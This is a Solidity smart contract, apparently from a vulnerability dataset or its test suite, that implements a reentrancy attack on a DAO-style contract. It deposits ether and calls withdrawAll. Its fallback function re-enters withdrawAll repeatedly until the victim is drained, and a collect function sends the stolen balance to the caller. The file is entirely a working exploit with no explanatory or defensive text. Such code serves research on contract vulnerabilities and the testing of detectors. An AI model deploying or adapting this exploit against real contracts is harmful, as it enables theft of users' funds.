pragma solidity ^0.4.24;

import "../dataset/reentrancy/reentrancy_dao.sol";

contract ReentrancyDAOAttack {
    ReentrancyDAO public victim;
    uint public depositAmount;

    constructor(address _victim) public {
        victim = ReentrancyDAO(_victim);
    }

    function attack() public payable {
        depositAmount = msg.value;
        victim.deposit.value(msg.value)();
        victim.withdrawAll();
    }

    function () public payable {
        if (address(victim).balance >= depositAmount) {
            victim.withdrawAll();
        }
    }

    function collect() public {
        msg.sender.transfer(address(this).balance);
    }
}
